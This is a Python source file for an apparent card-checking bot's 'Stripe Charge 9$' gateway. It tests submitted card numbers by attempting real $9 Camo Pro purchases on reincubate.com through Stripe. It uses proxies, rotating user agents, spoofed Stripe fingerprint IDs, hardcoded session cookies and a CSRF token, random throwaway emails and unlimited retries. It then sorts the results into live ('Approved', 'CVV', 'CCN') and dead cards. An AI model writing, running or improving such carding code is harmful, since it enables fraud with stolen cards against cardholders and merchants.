import requests
import urllib.parse
import json
import os
import asyncio
import random
import time
from typing import Dict, Any
from .base import BaseGateway
from .utils import validate_card_format, get_card_info, async_safe_request

# HTTP Proxy configuration from Replit Secrets (single URL)
HTTP_PROXY_URL = os.getenv('HTTP_PROXY_URL', '')

PROXY_CONFIG = {
    'http': HTTP_PROXY_URL,
    'https': HTTP_PROXY_URL
}

def get_random_proxy():
    """Return the configured proxy"""
    return PROXY_CONFIG

USER_AGENTS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:124.0) Gecko/20100101 Firefox/124.0',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.3 Safari/605.1.15',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36 Edg/119.0.0.0',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.3 Mobile/15E148 Safari/604.1',
    'Mozilla/5.0 (iPad; CPU OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1',
    'Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36',
    'Mozilla/5.0 (Linux; Android 14; Pixel 8 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Mobile Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36',
    'Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:123.0) Gecko/20100101 Firefox/123.0',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36'
]

def get_random_user_agent():
    """Get a random User-Agent from the list"""
    return random.choice(USER_AGENTS)


class StripeChargeGateway(BaseGateway):
    """
    Stripe Charge 9$ Gateway using Reincubate.com (Camo Pro Monthly)
    Uses Mobile Proxy
    """
    
    @property
    def name(self) -> str:
        return "Stripe Charge 9$"
    
    @property
    def code(self) -> str:
        return "stripe_charge"
    
    @property
    def description(self) -> str:
        return "Stripe 9$ charge via Reincubate Camo Pro Monthly (Mobile Proxy)"
    
    def __init__(self):
        self.stripe_public_key = os.getenv('REINCUBATE_STRIPE_KEY')
        
        if not self.stripe_public_key:
            raise ValueError(
                "REINCUBATE_STRIPE_KEY environment variable is required for Stripe Charge 9$ gateway. "
                "Please set it in your environment secrets."
            )
    
    async def check_card(
        self,
        card_number: str,
        exp_month: str,
        exp_year: str,
        cvv: str,
        user_id: int,
        turbo_mode: bool = False,
        retry_count: int = 0,
        max_retries: int = 3
    ) -> Dict[str, Any]:
        """
        Check card using Stripe Charge 9$ (Reincubate) flow
        """
        print("\n" + "=" * 60)
        print("🚀 STRIPE CHARGE 9$ GATEWAY")
        print("=" * 60)
        
        is_valid, validation_message = validate_card_format(card_number, exp_month, exp_year, cvv)
        
        if not is_valid:
            print(f"❌ VALIDATION FAILED: {validation_message}")
            card_info = get_card_info(card_number)
            
            status = "Dead" if validation_message == "Card expired" else "Validation Failed"
            response_msg = "Card expired ❌" if validation_message == "Card expired" else validation_message
            
            return {
                'status': status,
                'message': response_msg,
                'response': response_msg,
                'bin_info': card_info,
                'gateway': self.code
            }
        
        card_info = get_card_info(card_number)
        
        print(f"🌍 Card Country: {card_info.get('country', 'Unknown')}")
        print(f"💳 Card Brand: {card_info.get('brand', 'Unknown')}")
        print("=" * 60)
        
        try:
            year_str = exp_year if len(exp_year) == 4 else f"20{exp_year}"
            
            # Create session to maintain cookies across requests
            session = requests.Session()
            session.proxies = get_random_proxy()
            
            print("\n[Step 1] Visiting checkout page...")
            print("=" * 60)
            await self._visit_checkout(session)
            print("✅ Checkout page visited")
            print("=" * 60)
            
            print("\n[Step 2] Creating Stripe payment method...")
            print("=" * 60)
            payment_method_id = await self._create_payment_method(
                card_number,
                cvv,
                exp_month,
                year_str
            )
            
            if not payment_method_id:
                return {
                    'status': 'Error',
                    'message': 'Failed to create payment method',
                    'response': 'Failed to create payment method',
                    'bin_info': card_info,
                    'gateway': self.code
                }
            
            print(f"✅ Payment Method Created: {payment_method_id}")
            print("=" * 60)
            
            print("\n[Step 3] Processing purchase...")
            print("=" * 60)
            purchase_response = await self._process_purchase(payment_method_id, session)
            
            if not purchase_response:
                return {
                    'status': 'Error',
                    'message': 'Failed to process purchase',
                    'response': 'Failed to process purchase',
                    'bin_info': card_info,
                    'gateway': self.code
                }
            
            status, message = self._classify_response(purchase_response)
            
            print(f"📊 Result: {status} - {message}")
            print("=" * 60)
            
            return {
                'status': status,
                'message': message,
                'response': json.dumps(purchase_response, indent=2) if isinstance(purchase_response, dict) else str(purchase_response),
                'bin_info': card_info,
                'gateway': self.code
            }
            
        except Exception as e:
            print(f"\n❌ Error in Stripe Charge: {e}")
            return {
                'status': 'Error',
                'message': str(e),
                'response': str(e),
                'bin_info': card_info,
                'gateway': self.code
            }
    
    async def _visit_checkout(self, session):
        """
        Step 1: Visit checkout page to establish session and get cookies
        """
        url = "https://reincubate.com/checkout/?app=camo&product=camo-pro-monthly"
        
        headers = {
            'User-Agent': get_random_user_agent(),
            'Pragma': 'no-cache',
            'Accept': '*/*'
        }
        
        async def make_request():
            loop = asyncio.get_event_loop()
            return await loop.run_in_executor(
                None,
                lambda: session.get(url, headers=headers, timeout=15)
            )
        
        response = await async_safe_request(make_request, "Visit Checkout")
        print(f"🍪 Cookies received: {len(session.cookies)} cookies")
        for cookie in session.cookies:
            print(f"   - {cookie.name}: {cookie.value[:20]}...")
        return response.status_code == 200
    
    async def _create_payment_method(self, card_number, cvv, exp_month, exp_year):
        """
        Step 2: Create Stripe payment method
        Returns: payment_method_id
        """
        url = "https://api.stripe.com/v1/payment_methods"
        
        headers = {
            'User-Agent': get_random_user_agent(),
            'Pragma': 'no-cache',
            'Accept': '*/*',
            'Content-Type': 'application/x-www-form-urlencoded'
        }
        
        guid = f"fbf703f2-e875-490a-976a-66dec396bb0{random.randint(1000000, 9999999)}"
        muid = f"db71182a-43e3-4eee-8a1b-53eb3926f211{random.randint(100000, 999999)}"
        sid = f"8a7b62f8-58dc-4ef3-ae31-4d9078d3771{random.randint(100000, 999999)}"
        
        data = {
            'type': 'card',
            'billing_details[address][country]': 'US',
            'card[number]': card_number,
            'card[cvc]': cvv,
            'card[exp_month]': exp_month,
            'card[exp_year]': exp_year,
            'guid': guid,
            'muid': muid,
            'sid': sid,
            'payment_user_agent': 'stripe.js/ec427ce4cf; stripe-js-v3/ec427ce4cf; card-element',
            'referrer': 'https://reincubate.com',
            'key': self.stripe_public_key
        }
        
        async def make_request():
            loop = asyncio.get_event_loop()
            proxy = get_random_proxy()
            return await loop.run_in_executor(
                None,
                lambda: requests.post(url, data=data, headers=headers, proxies=proxy, timeout=15)
            )
        
        response = await async_safe_request(make_request, "Create Payment Method")
        
        print(f"Status Code: {response.status_code}")
        
        response_data = response.json()
        payment_method_id = response_data.get('id')
        
        if payment_method_id:
            print(f"Payment Method ID: {payment_method_id}")
            return payment_method_id
        else:
            print(f"❌ No payment method ID in response")
            print(f"Response: {response.text[:200]}")
            return None
    
    async def _process_purchase(self, payment_method_id, session):
        """
        Step 3: Process purchase with payment method using static cookies
        """
        url = "https://uds.reincubate.com/api/purchases"
        
        num = random.randint(10, 1000000)
        
        # Static cookies that don't change
        cookies_str = "_gcl_au=1.1.2059746290.1759984195; _ga=GA1.1.160919683.1759984195; _fbp=fb.1.1759984195609.779620355402702257; udscsrftoken=DLz4Hq9mNOOYqsOYYVMH6FU0ve507QEK0ZtLKqx7E5nhC1xE5vHNhrz7DL5GfoEU; _uetsid=9e427050a4c811f080c563cabddb989e; _uetvid=9e4299a0a4c811f092246f7b826fe506; __stripe_mid=db71182a-43e3-4eee-8a1b-53eb3926f211df2534; __stripe_sid=47835233-5690-4a15-a2ec-2d00a5074b456d1687; _ga_WZ4DCKE2NC=GS2.1.s1759984195$o1$g1$t1759984246$j9$l0$h0"
        
        csrf_token = 'DLz4Hq9mNOOYqsOYYVMH6FU0ve507QEK0ZtLKqx7E5nhC1xE5vHNhrz7DL5GfoEU'
        
        headers = {
            'host': 'uds.reincubate.com',
            'accept': 'application/json, text/plain, */*',
            'accept-language': 'en-US,en;q=0.9,ar;q=0.8',
            'content-type': 'application/json',
            'cookie': cookies_str,
            'origin': 'https://reincubate.com',
            'priority': 'u=1, i',
            'referer': 'https://reincubate.com/',
            'ri-language': 'en',
            'sec-ch-ua': '"Chromium";v="140", "Not=A?Brand";v="24", "Google Chrome";v="140"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-site',
            'user-agent': get_random_user_agent(),
            'x-csrftoken': csrf_token
        }
        
        data = {
            "method": "card",
            "email": f"fathi.wbs+{num}@gmail.com",
            "billing_address_postcode": "90001",
            "company_name": "",
            "tax_id_number": None,
            "country": "US",
            "currency": "USD",
            "product": "camo-pro-monthly",
            "quantity": 1,
            "type": None,
            "license": None,
            "processor_payload": {
                "stripe_payment_method_id": payment_method_id
            },
            "_tracking": {
                "os_type": "windows"
            }
        }
        
        print(f"🍪 Using static cookies with CSRF token: {csrf_token[:20]}...")
        
        # Make request with infinite retry for network errors and internal_server_error
        # Only stop when we get a valid card response (approved/declined/cvv/etc.)
        attempt = 0
        while True:
            attempt += 1
            try:
                loop = asyncio.get_event_loop()
                proxy = get_random_proxy()
                response = await loop.run_in_executor(
                    None,
                    lambda: requests.post(url, json=data, headers=headers, proxies=proxy, timeout=20)
                )
                
                print(f"Status Code: {response.status_code}")
                print(f"Response Body: {response.text[:1000]}")
                
                # Check if response contains internal_server_error
                response_text = response.text.lower()
                if 'internal_server_error' in response_text or 'internal server error' in response_text:
                    print(f"⚠️ Internal Server Error detected (Attempt #{attempt})")
                    print(f"🔄 Retrying until server responds properly...")
                    await asyncio.sleep(2)
                    continue
                
                # Valid response codes (approved, declined, errors, etc.)
                if response.status_code in [200, 201, 400]:
                    break
                    
                # Other HTTP errors - retry
                print(f"⚠️ HTTP {response.status_code} (Attempt #{attempt})")
                print(f"🔄 Retrying...")
                await asyncio.sleep(2)
                    
            except (requests.exceptions.Timeout, requests.exceptions.ConnectionError) as e:
                print(f"⚠️ Connection error (Attempt #{attempt}): {str(e)}")
                print(f"🔄 Retrying in 2 seconds...")
                await asyncio.sleep(2)
                
            except Exception as e:
                print(f"⚠️ Unexpected error (Attempt #{attempt}): {str(e)}")
                print(f"🔄 Retrying in 2 seconds...")
                await asyncio.sleep(2)
        
        if response.status_code == 200 or response.status_code == 201:
            try:
                return response.json()
            except:
                return response.text
        else:
            try:
                return response.json()
            except:
                return response.text
    
    def _classify_response(self, response):
        """
        Classify the response from purchase attempt
        """
        response_str = json.dumps(response) if isinstance(response, dict) else str(response)
        response_lower = response_str.lower()
        
        if 'purchase-thanks' in response_lower or 'success' in response_lower:
            return 'Approved', 'Charged 9$ Successfully!'
        
        elif 'your card was declined' in response_lower:
            return 'Declined', 'Your card was declined ❌'
        
        elif 'invalid account' in response_lower:
            return 'Declined', 'Invalid account ❌'
        
        elif 'your card number is incorrect' in response_lower:
            return 'Declined', 'Your card number is incorrect ❌'
        
        elif 'insufficient funds' in response_lower or 'your card has insufficient funds' in response_lower:
            return 'CVV', 'Insufficient Funds ✅'
        
        elif 'security code is incorrect' in response_lower or "your card's security code is incorrect" in response_lower:
            return 'CCN', 'CVV Mismatch ✅'
        
        elif 'message' in response_str:
            try:
                msg = response.get('message', '') if isinstance(response, dict) else ''
                if msg:
                    return 'Declined', msg
            except:
                pass
        
        return 'Unknown', response_str[:200]
